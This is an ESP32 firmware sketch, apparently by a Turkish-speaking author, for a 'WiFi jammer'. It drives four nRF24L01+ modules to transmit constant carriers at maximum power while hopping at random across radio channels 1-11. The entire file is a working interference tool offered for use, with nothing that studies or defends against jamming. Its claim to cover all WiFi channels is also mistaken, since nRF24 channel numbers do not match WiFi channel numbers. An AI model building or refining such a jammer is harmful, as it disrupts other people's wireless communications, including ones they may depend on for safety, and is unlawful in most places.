// WiFi Jammer - Ultimate Mode
// Target: All WiFi channels with maximum power
// Modules: 4 nRF24L01+ (2 HSPI + 2 VSPI)

#include "RF24.h"
#include <SPI.h>
#include "esp_wifi.h"

SPIClass hspi(HSPI);
SPIClass vspi(VSPI);
RF24 radio1(26, 15);  // Module 1 HSPI
RF24 radio2(27, 25);  // Module 2 HSPI
RF24 radio3(4, 2);    // Module 3 VSPI
RF24 radio4(16, 17);  // Module 4 VSPI

uint8_t payload[32];

void configureRadio(RF24 &radio, byte channel) {
  radio.setAutoAck(false);
  radio.stopListening();
  radio.setRetries(0, 0);
  radio.setPALevel(RF24_PA_MAX, true);
  radio.setDataRate(RF24_1MBPS);
  radio.setCRCLength(RF24_CRC_DISABLED);
  radio.setPayloadSize(32);
  radio.startConstCarrier(RF24_PA_MAX, channel);
}

void setup() {
  esp_wifi_stop();
  esp_wifi_deinit();
  esp_wifi_disconnect();

  memset(payload, 0xFF, 32);

  pinMode(15, OUTPUT); digitalWrite(15, HIGH);
  pinMode(25, OUTPUT); digitalWrite(25, HIGH);
  pinMode(2, OUTPUT);  digitalWrite(2, HIGH);
  pinMode(17, OUTPUT); digitalWrite(17, HIGH);

  hspi.begin(14, 12, 13);
  vspi.begin(18, 19, 23);
  delay(100);

  Serial.begin(115200);
  Serial.println("========================================");
  Serial.println("      WIFI JAMMER - ULTIMATE MODE        ");
  Serial.println("========================================");

  Serial.print("[M1] ");
  bool m1 = radio1.begin(&hspi);
  if (m1 && radio1.isChipConnected()) { configureRadio(radio1, 1); Serial.println("OK"); }
  else Serial.println("HATA!");

  Serial.print("[M2] ");
  bool m2 = radio2.begin(&hspi);
  if (m2 && radio2.isChipConnected()) { configureRadio(radio2, 1); Serial.println("OK"); }
  else Serial.println("HATA!");

  Serial.print("[M3] ");
  bool m3 = radio3.begin(&vspi);
  if (m3 && radio3.isChipConnected()) { configureRadio(radio3, 1); Serial.println("OK"); }
  else Serial.println("HATA!");

  Serial.print("[M4] ");
  bool m4 = radio4.begin(&vspi);
  if (m4 && radio4.isChipConnected()) { configureRadio(radio4, 1); Serial.println("OK"); }
  else Serial.println("HATA!");

  Serial.println("[BASLADI] WIFI JAMMER - ULTIMATE MODE");
}

#define WIFI_CHANNELS 11

void loop() {
  // All modules: WiFi channels 1-11 ultra-fast pseudo-random hopping (2000 hops)
  for (int i=0; i<2000; i++) {
    radio1.setChannel(random(WIFI_CHANNELS) + 1);
    radio2.setChannel(random(WIFI_CHANNELS) + 1);
    radio3.setChannel(random(WIFI_CHANNELS) + 1);
    radio4.setChannel(random(WIFI_CHANNELS) + 1);
  }
}